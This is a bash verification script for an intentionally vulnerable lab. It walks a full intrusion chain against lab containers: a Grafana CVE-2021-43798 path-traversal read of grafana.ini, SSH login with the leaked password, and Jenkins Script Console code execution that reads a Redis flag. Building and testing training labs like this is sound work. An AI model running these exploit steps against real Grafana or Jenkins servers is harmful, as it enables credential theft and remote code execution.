#!/usr/bin/env bash
# End-to-end smoke test for the intentionally vulnerable enterprise-chain lab.
# Usage: ./verify.sh
set -euo pipefail
cd "$(dirname "$0")"
if [ -f .env ]; then set -a; . ./.env; set +a; fi
LAB_HOST=${LAB_HOST:-127.0.0.1}

compose() { docker compose -f docker-compose.yml "$@"; }

wait_http() {
  local url=$1
  for _ in $(seq 1 60); do
    if curl -fsS "$url" >/dev/null 2>&1; then return 0; fi
    sleep 2
  done
  echo "timeout waiting for $url" >&2
  return 1
}

echo "[1/5] Grafana health"
wait_http "http://${LAB_HOST}:13000/api/health"
curl -fsS "http://${LAB_HOST}:13000/api/health" | grep -Eq '"version"[[:space:]]*:[[:space:]]*"8\.2\.0"'
echo "  ok"

echo "[2/5] CVE-2021-43798 reads grafana.ini"
leak=$(curl --path-as-is -fsS \
  "http://${LAB_HOST}:13000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini")
grep -q 'Pivot@2024' <<<"$leak"
echo "  ok (DMZ jump credential leaked)"

echo "[3/5] SSH password login to dmz-jump"
compose exec -T dmz-jump sshpass -p 'Pivot@2024' ssh \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o ConnectTimeout=3 -o LogLevel=ERROR \
  pivot@127.0.0.1 'grep -q Jenkins@2024 ~/office.txt'
echo "  ok (leaked credential logs in and exposes the office note)"

echo "[4/5] dmz-jump reaches the office network"
compose exec -T dmz-jump sh -c \
  'for i in $(seq 1 60); do nc -z -w 2 office-jenkins 8080 && exit 0; sleep 2; done; exit 1'
compose exec -T dmz-jump sh -c "getent hosts office-jenkins | grep -q 172.28.20.20"
compose exec -T dmz-jump sh -c \
  "printf 'GET /login HTTP/1.0\r\nHost: office-jenkins\r\n\r\n' | nc -w 3 office-jenkins 8080 | grep -qi jenkins"
# Jenkins listens before it finishes initializing; /api/json returns 503 during
# that window. Wait for an authenticated 200 before exercising Script Console.
compose exec -T dmz-jump sh -c \
  'for i in $(seq 1 120); do code=$(curl -s -o /dev/null -w "%{http_code}" -u admin:Jenkins@2024 http://office-jenkins:8080/api/json); [ "$code" = "200" ] && exit 0; sleep 2; done; exit 1'
echo "  ok (office Jenkins reachable only via the jump host)"

echo "[5/5] Jenkins Script Console RCE reads the core flag"
compose exec -T core-redis sh -c \
  'for i in $(seq 1 30); do [ -n "$(redis-cli GET flag)" ] && exit 0; sleep 1; done; exit 1'
compose exec -T dmz-jump sh -s <<'EOS'
set -e
base=http://office-jenkins:8080
auth='admin:Jenkins@2024'
crumb_json=$(curl -fsS -u "$auth" -c /tmp/jenkins.cookies "$base/crumbIssuer/api/json")
crumb=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumb":"\([^"]*\)".*/\1/p')
field=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumbRequestField":"\([^"]*\)".*/\1/p')
script='def s = new Socket("core-redis", 6379); s.soTimeout = 2000; def r = new BufferedReader(new InputStreamReader(s.inputStream, "UTF-8")); s.outputStream.write("GET flag\r\n".getBytes("UTF-8")); println r.readLine(); println r.readLine(); s.close()'
curl -fsS -u "$auth" -b /tmp/jenkins.cookies -H "$field: $crumb" \
  --data-urlencode "script=$script" "$base/script" | grep -c 'FLAG{' >/dev/null
EOS
echo "  ok (flag read through the second pivot)"

echo "ALL CHECKS PASSED"
